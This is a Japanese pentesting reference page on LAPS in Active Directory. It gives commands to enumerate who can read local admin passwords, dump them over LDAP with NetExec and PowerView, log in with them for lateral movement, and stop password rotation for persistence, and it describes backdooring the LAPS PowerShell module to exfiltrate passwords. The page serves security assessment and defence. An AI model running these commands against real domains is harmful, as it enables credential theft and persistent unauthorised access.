# LAPS

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>基本情報

評価中に遭遇する可能性があるLAPSの種類は、現在**2つ**です。

- **従来のMicrosoft LAPS**：ローカル管理者のパスワードを **`ms-Mcs-AdmPwd`** に、有効期限を **`ms-Mcs-AdmPwdExpirationTime`** に保存します。
- **Windows LAPS**（2023年4月の更新プログラム以降、Windowsに組み込み）：従来モードを引き続きエミュレートできますが、ネイティブモードでは **`msLAPS-*`** 属性を使用し、**パスワードの暗号化**、**パスワード履歴**、ドメインコントローラー向けの**DSRMパスワードのバックアップ**にも対応しています。

LAPSは**ローカル管理者のパスワード**を管理し、ドメイン参加済みコンピューターごとに**固有のランダムなパスワードを設定し、頻繁に変更する**よう設計されています。これらの属性を読み取れる場合、通常は**影響を受けるホストでローカル管理者として権限を取得**できます。多くの環境では、重要なのはパスワードそのものを読み取ることだけでなく、パスワード属性へのアクセスを**誰に委任しているか**を特定することです。

### <span class="translation-source-anchor" id="legacy-microsoft-laps-attributes"></span>従来のMicrosoft LAPS属性

ドメイン内のコンピューターオブジェクトでは、従来のMicrosoft LAPSを実装すると、次の2つの属性が追加されます。<sup>[[1]](#references)</sup>

- **`ms-Mcs-AdmPwd`**：**平文の管理者パスワード**
- **`ms-Mcs-AdmPwdExpirationTime`**：**パスワードの有効期限**

### <span class="translation-source-anchor" id="windows-laps-attributes"></span>Windows LAPSの属性

ネイティブWindows LAPSでは、コンピューターオブジェクトに複数の新しい属性が追加されます。<sup>[[2]](#references)</sup>

- **`msLAPS-Password`**：暗号化が有効でない場合にJSONとして保存される、平文パスワードのデータ
- **`msLAPS-PasswordExpirationTime`**：予定されている有効期限
- **`msLAPS-EncryptedPassword`**：現在のパスワードを暗号化したもの
- **`msLAPS-EncryptedPasswordHistory`**：暗号化されたパスワード履歴
- **`msLAPS-EncryptedDSRMPassword`** / **`msLAPS-EncryptedDSRMPasswordHistory`**：ドメインコントローラー向けの暗号化されたDSRMパスワードデータ
- **`msLAPS-CurrentPasswordVersion`**：新しいロールバック検出ロジックで使われるGUIDベースのバージョン追跡（Windows Server 2025のフォレストスキーマ）

**`msLAPS-Password`** が読み取り可能な場合、その値はアカウント名、更新日時、平文パスワードを含むJSONオブジェクトです。例：<sup>[[2]](#references)</sup>

```json
{"n":"Administrator","t":"1d8161b41c41cde","p":"A6a3#7%..."}
```

### <span class="translation-source-anchor" id="check-if-activated"></span>有効化されているか確認

```bash
# Legacy Microsoft LAPS policy
reg query "HKLM\Software\Policies\Microsoft Services\AdmPwd" /v AdmPwdEnabled

dir "C:\Program Files\LAPS\CSE"
# Check if that folder exists and contains AdmPwd.dll

# Native Windows LAPS binaries / PowerShell module
Get-Command *Laps*
dir "$env:windir\System32\LAPS"

# Find GPOs that have "LAPS" or some other descriptive term in the name
Get-DomainGPO | ? { $_.DisplayName -like "*laps*" } | select DisplayName, Name, GPCFileSysPath | fl

# Legacy Microsoft LAPS-enabled computers (any Domain User can usually read the expiration attribute)
Get-DomainObject -SearchBase "LDAP://DC=sub,DC=domain,DC=local" |
  ? { $_."ms-mcs-admpwdexpirationtime" -ne $null } |
  select DnsHostname

# Native Windows LAPS-enabled computers
Get-DomainObject -LDAPFilter '(|(msLAPS-PasswordExpirationTime=*)(msLAPS-EncryptedPassword=*)(msLAPS-Password=*))' |
  select DnsHostname
```

## <span class="translation-source-anchor" id="laps-password-access"></span>LAPSパスワードへのアクセス

**LAPS ポリシーの生データをダウンロード**するには、`\\dc\SysVol\domain\Policies\{4A8A4E8E-929F-401A-95BD-A7D40E0976C8}\Machine\Registry.pol`からダウンロードし、その後、**`Parse-PolFile`** を「 [**GPRegistryPolicyParser**](https://github.com/PowerShell/GPRegistryPolicyParser)」パッケージのコマンドレットを使うと、このファイルを人間が読める形式に変換できます。

### <span class="translation-source-anchor" id="legacy-microsoft-laps-powershell-cmdlets"></span>従来の Microsoft LAPS PowerShell コマンドレット

従来の LAPS モジュールがインストールされている場合、通常は次のコマンドレットを使用できます。

```bash
Get-Command *AdmPwd*

CommandType     Name                                               Version    Source
-----------     ----                                               -------    ------
Cmdlet          Find-AdmPwdExtendedRights                          5.0.0.0    AdmPwd.PS
Cmdlet          Get-AdmPwdPassword                                 5.0.0.0    AdmPwd.PS
Cmdlet          Reset-AdmPwdPassword                               5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdAuditing                                 5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdComputerSelfPermission                   5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdReadPasswordPermission                   5.0.0.0    AdmPwd.PS
Cmdlet          Set-AdmPwdResetPasswordPermission                  5.0.0.0    AdmPwd.PS
Cmdlet          Update-AdmPwdADSchema                              5.0.0.0    AdmPwd.PS

# List who can read the LAPS password of the given OU
Find-AdmPwdExtendedRights -Identity Workstations | fl

# Read the password
Get-AdmPwdPassword -ComputerName wkstn-2 | fl
```

### <span class="translation-source-anchor" id="windows-laps-powershell-cmdlets"></span>Windows LAPS PowerShell コマンドレット

Windows に標準搭載されている Windows LAPS には、新しい PowerShell モジュールとコマンドレットが用意されています。

```bash
Get-Command *Laps*

# Discover who has extended rights over the OU
Find-LapsADExtendedRights -Identity Workstations

# Read a password from AD
Get-LapsADPassword -Identity wkstn-2 -AsPlainText

# Include password history if encryption/history is enabled
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -IncludeHistory

# Query DSRM password from a DC object
Get-LapsADPassword -Identity dc01.contoso.local -AsPlainText

# Use alternate credentials for an authorized decryptor
$cred = Get-Credential CONTOSO\LAPSDecryptor
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -DecryptionCredential $cred
```

ここでは、いくつか運用上の詳細が重要です。<sup>[[3]](#references)</sup>

- **`Get-LapsADPassword`** は、**従来の LAPS**、**平文の Windows LAPS**、**暗号化された Windows LAPS**を自動的に処理します。
- パスワードが暗号化されており、**読み取る**ことはできても**復号**できない場合、コマンドレットは平文パスワードを返せない場合でも、**`Source`**、**`DecryptionStatus`**、および **`AuthorizedDecryptor`** などのメタデータを返します。
- **暗号化された Windows LAPS**では、**読み取り権限**と**復号権限**は**別々に制御**されます。OU / オブジェクトの読み取りアクセス権があっても、**`msLAPS-EncryptedPassword`** を復号できるとは限りません。
- **パスワード履歴**を利用できるのは、**Windows LAPS の暗号化**が有効な場合のみです。
- ドメイン コントローラーでは、返されるソースが **`EncryptedDSRMPassword`** の場合があります。

評価時に役立つのは、**`AuthorizedDecryptor`** フィールドから**どのユーザーまたはグループ向けに blob が暗号化されたか**がわかるためです。これにより、パスワードの読み取りに失敗しても、新たな権限昇格の標的が見つかることがあります。

### PowerView / LDAP

**PowerView**を使って、**誰がパスワードを読み取れるかを確認し、パスワードを読み取る**こともできます。

```bash
# Legacy Microsoft LAPS: find principals with rights over the OU
Find-AdmPwdExtendedRights -Identity Workstations | fl

# Legacy Microsoft LAPS: read the password directly from LDAP
Get-DomainObject -Identity wkstn-2 -Properties ms-Mcs-AdmPwd,ms-Mcs-AdmPwdExpirationTime

# Native Windows LAPS clear-text mode
Get-DomainObject -Identity wkstn-2 -Properties msLAPS-Password,msLAPS-PasswordExpirationTime
```

**`msLAPS-Password`** が読み取り可能な場合は、返された JSON を解析し、パスワードには **`p`** を、管理対象のローカル管理者アカウント名には **`n`** を抽出します。

```bash
# Extract both the password and the real managed account name
$laps = (Get-DomainObject -Identity wkstn-2 -Properties msLAPS-Password)."msLAPS-Password" | ConvertFrom-Json
$laps.n
$laps.p
```

新しい環境では、この **`n`** フィールドが重要です。**Windows LAPS の自動アカウント管理**では、組み込みの **`Administrator`** ではなく、**カスタム アカウント**を対象にでき、新しい **Windows 11 24H2 / Windows Server 2025** システムでは、そのアカウント名を**ランダム化**することもできます。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="linux--remote-tooling"></span>Linux / リモート ツール

最新のツールは、従来の Microsoft LAPS と Windows LAPS の両方に対応しています。

```bash
# NetExec / CrackMapExec lineage: dump LAPS values over LDAP
nxc ldap 10.10.10.10 -u user -p password -M laps

# Filter to a subset of computers
nxc ldap 10.10.10.10 -u user -p password -M laps -o COMPUTER='WKSTN-*'

# Use read LAPS access to authenticate to hosts at scale
nxc smb 10.10.10.0/24 -u user-can-read-laps -p 'Passw0rd!' --laps

# If the local admin name is not Administrator
nxc smb 10.10.10.0/24 -u user-can-read-laps -p 'Passw0rd!' --laps customadmin

# Legacy Microsoft LAPS with bloodyAD
bloodyAD --host 10.10.10.10 -d contoso.local -u user -p 'Passw0rd!' \
  get search --filter '(ms-mcs-admpwdexpirationtime=*)' \
  --attr ms-mcs-admpwd,ms-mcs-admpwdexpirationtime
```

Notes:

- 最近の **NetExec** ビルドは、**`ms-Mcs-AdmPwd`**、**`msLAPS-Password`**、**`msLAPS-EncryptedPassword`** に対応しています。
- **`pyLAPS`** は Linux から**従来の Microsoft LAPS**を扱う場合に引き続き便利ですが、対象は **`ms-Mcs-AdmPwd`** のみです。
- **`LAPS4LINUX`**、**`dpapi-ng`** ベースのツール、最近の**NetExec**ワークフローなど、新しいクロスプラットフォームツールも、Windows以外のホストから**ネイティブ Windows LAPS**を扱えます。
- 環境で**暗号化された Windows LAPS**を使用している場合、LDAPを単純に読み取るだけでは不十分です。**復号を許可されたユーザー**（またはオフラインのドメイン DPAPI-NG ルートキー情報など、同等の復号素材）である必要もあります。<sup>[[5]](#references)</sup>
- **Windows 11 24H2 / Windows Server 2025**では、管理対象のローカル管理者が常に **`Administrator`** であるとは限りません。自動アカウント管理では、カスタムアカウントを作成し、必要に応じてその名前をランダム化できます。そのため、**`--laps`** を大規模に使用する前に、**`n`** / **`Account`** でアカウント名を確認してください。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="directory-synchronization-abuse"></span>ディレクトリ同期権限の悪用

各コンピューターオブジェクトへの直接の読み取りアクセスではなく、ドメインレベルの**ディレクトリ同期**権限がある場合でも、LAPSが役立つことがあります。

**`DS-Replication-Get-Changes`** と **`DS-Replication-Get-Changes-In-Filtered-Set`** または **`DS-Replication-Get-Changes-All`** を組み合わせると、次の属性を同期できます。**機密 / RODCフィルター対象**の属性。たとえば、従来の **`ms-Mcs-AdmPwd`** などです。BloodHoundでは、これを **`SyncLAPSPassword`** としてモデル化しています。レプリケーション権限の背景については、[DCSync](dcsync.md)を参照してください。

## LAPSToolkit

[LAPSToolkit](https://github.com/leoloobeek/LAPSToolkit)を使うと、複数の関数でLAPSを列挙できます。<sup>[[6]](#references)</sup>\
その1つは、LAPSが有効になっている**すべてのコンピューター**について **`ExtendedRights`** を解析する機能です。これにより、**LAPSパスワードの読み取りを委任された** **グループ**が具体的にわかります。多くの場合、これらのグループには保護されたグループのユーザーが含まれます。\
ドメインに**コンピューターを参加させた** **アカウント**には、そのホストに対する`All Extended Rights`が付与され、この権限によって**アカウント**は**パスワードを読み取る**ことができます。列挙すると、ホスト上のLAPSパスワードを読み取れるユーザーアカウントが見つかることがあります。これは、LAPSパスワードを読み取れる**特定のADユーザーを標的にする**のに役立ちます。

```bash
# Get groups that can read passwords
Find-LAPSDelegatedGroups

OrgUnit                                           Delegated Groups
-------                                           ----------------
OU=Servers,DC=DOMAIN_NAME,DC=LOCAL                DOMAIN_NAME\Domain Admins
OU=Workstations,DC=DOMAIN_NAME,DC=LOCAL           DOMAIN_NAME\LAPS Admin

# Checks the rights on each computer with LAPS enabled for any groups
# with read access and users with "All Extended Rights"
Find-AdmPwdExtendedRights
ComputerName                Identity                    Reason
------------                --------                    ------
MSQL01.DOMAIN_NAME.LOCAL    DOMAIN_NAME\Domain Admins   Delegated
MSQL01.DOMAIN_NAME.LOCAL    DOMAIN_NAME\LAPS Admins     Delegated

# Get computers with LAPS enabled, expiration time and the password (if you have access)
Get-LAPSComputers
ComputerName                Password       Expiration
------------                --------       ----------
DC01.DOMAIN_NAME.LOCAL      j&gR+A(s976Rf% 12/10/2022 13:24:41
```

## <span class="translation-source-anchor" id="dumping-laps-passwords-with-netexec--crackmapexec"></span>NetExec / CrackMapExecを使ったLAPSパスワードのダンプ

対話型のPowerShellを使えない場合は、LDAP経由でこの権限をリモートから悪用できます。

```bash
# Legacy syntax still widely seen in writeups
crackmapexec ldap 10.10.10.10 -u user -p password --kdcHost 10.10.10.10 -M laps

# Current project name / syntax
nxc ldap 10.10.10.10 -u user -p password -M laps
```

これにより、ユーザーが読み取り可能なLAPSシークレットがすべてダンプされ、別のローカル管理者パスワードを使って横方向に移動できます。

## <span class="translation-source-anchor" id="using-laps-password"></span>LAPSパスワードの使用

```bash
xfreerdp /v:192.168.1.1:3389 /u:Administrator
Password: 2Z@Ae)7!{9#Cq

python psexec.py Administrator@web.example.com
Password: 2Z@Ae)7!{9#Cq
```

## <span class="translation-source-anchor" id="laps-persistence"></span>LAPS による永続化

### <span class="translation-source-anchor" id="expiration-date"></span>有効期限

管理者権限を取得したら、**パスワードを取得**し、**有効期限を将来の日付に設定**することで、マシンが**パスワード**を**更新**するのを**防止**できます。

従来の Microsoft LAPS：

```bash
# Get expiration time
Get-DomainObject -Identity computer-21 -Properties ms-mcs-admpwdexpirationtime

# Change expiration time
## SYSTEM on the computer is needed
Set-DomainObject -Identity wkstn-2 -Set @{"ms-mcs-admpwdexpirationtime"="232609935231523081"}
```

ネイティブ Windows LAPSでは、代わりに **`msLAPS-PasswordExpirationTime`** を使用します。

```bash
# Read the current expiration timestamp
Get-DomainObject -Identity wkstn-2 -Properties msLAPS-PasswordExpirationTime

# Push the expiration into the future
Set-DomainObject -Identity wkstn-2 -Set @{"msLAPS-PasswordExpirationTime"="133801632000000000"}
```

> [!WARNING]
> **管理者**が **`Reset-AdmPwdPassword`** / **`Reset-LapsPassword`** を使用した場合、または **ポリシーで要求される期間を超えてパスワードの有効期限が延長されないようにする**が有効になっている場合でも、パスワードはローテーションされます。

### <span class="translation-source-anchor" id="snapshot-rollback-caveat-on-newer-windows-laps"></span>新しい Windows LAPS におけるスナップショットのロールバックに関する注意点

古いスナップショット／イメージのロールバック手法は、最近の**Windows LAPS**の導入環境では**通用しにくくなっています**。**Windows 11 24H2 / Windows Server 2025**で、フォレストのスキーマに **`msLAPS-CurrentPasswordVersion`**（**Windows Server 2025 のフォレストスキーマ**）が含まれている場合、クライアントはローカルにキャッシュされた GUID と AD に保存されている値を比較し、ロールバックによって**不整合な状態**が生じると、**直ちにパスワードをローテーションします**。

実際には、スナップショットを利用した永続化や、以前の既知のローカル管理者パスワードを復元しようとする試みは、次の通常の有効期限まで持続せず、すぐに無効化される可能性があります。<sup>[[2]](#references)</sup>

この保護が適用されるのは**AD によって管理される Windows LAPS**のみであり、復元されたマシンが**AD に再認証できる**ことにも依存します。マシンが AD と通信できなくなった場合でも、**パスワード履歴**や**AD バックアップへのアクセス**が役立つ可能性があります。

### <span class="translation-source-anchor" id="automatic-account-management-tamper-caveat"></span>自動アカウント管理の改ざんに関する注意点

**自動アカウント管理**が有効な場合、Windows LAPS が管理対象のローカル管理者アカウントのライフサイクルを管理します。そのアカウントの予期しない名前変更、再構成、その他の改ざんの試みは、**`STATUS_POLICY_CONTROLLED_ACCOUNT`** / **`ERROR_POLICY_CONTROLLED_ACCOUNT`** で拒否されることがあり、そのため、管理対象の LAPS アカウントを密かに変更することに依存する永続化は、新しいエンドポイントでは通用しにくくなっています。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="recovering-historical-passwords-from-ad-backups"></span>AD バックアップから過去のパスワードを復元する

**Windows LAPS の暗号化とパスワード履歴**が有効になっている場合、マウントした AD バックアップが追加のシークレットの取得元となることがあります。マウントした AD スナップショットにアクセスし、**回復モード**を使用できれば、稼働中の DC に接続せずに、過去に保存されたパスワードを照会できます。<sup>[[3]](#references)</sup>

```bash
# Query a mounted AD snapshot on port 50000
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -Port 50000 -RecoveryMode

# Historical entries if history is enabled
Get-LapsADPassword -Identity wkstn-2 -AsPlainText -IncludeHistory -Port 50000 -RecoveryMode
```

これは主に、**AD バックアップの窃取**、**オフラインフォレンジックの悪用**、または**災害復旧メディアへのアクセス**に関係します。

### <span class="translation-source-anchor" id="backdoor"></span>バックドア

従来の Microsoft LAPS の元のソースコードは[こちら](https://github.com/GreyCorbel/admpwd)で確認できます。そのため、コードにバックドアを仕込むことが可能です（たとえば、`Main/AdmPwd.PS/Main.cs`の`Get-AdmPwdPassword`メソッド内で、新しいパスワードを何らかの方法で**外部に持ち出す、またはどこかに保存する**など）。

次に、新しい`AdmPwd.PS.dll`をコンパイルして、マシン上の`C:\Tools\admpwd\Main\AdmPwd.PS\bin\Debug\AdmPwd.PS.dll`にアップロードします（変更時刻も変更してください）。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Microsoft LAPS の概要 – ローカル管理者パスワード ソリューション](https://4sysops.com/archives/introduction-to-microsoft-laps-local-administrator-password-solution/)
- [2] [Windows Server Active Directory 用 Windows LAPS のスキーマと権限の拡張](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-technical-reference)
- [3] [Windows LAPS と Windows Server Active Directory の使用を開始する](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-scenarios-windows-server-active-directory)
- [4] [Windows LAPS のアカウント管理モード](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-concepts-account-management-modes)
- [5] [LAPS 2.0 の内部 – XPN Infosec ブログ](https://blog.xpnsec.com/lapsv2-internals/)
- [6] [LAPSToolkit - leoloobeek](https://github.com/leoloobeek/LAPSToolkit)

{{#include ../../banners/hacktricks-training.md}}
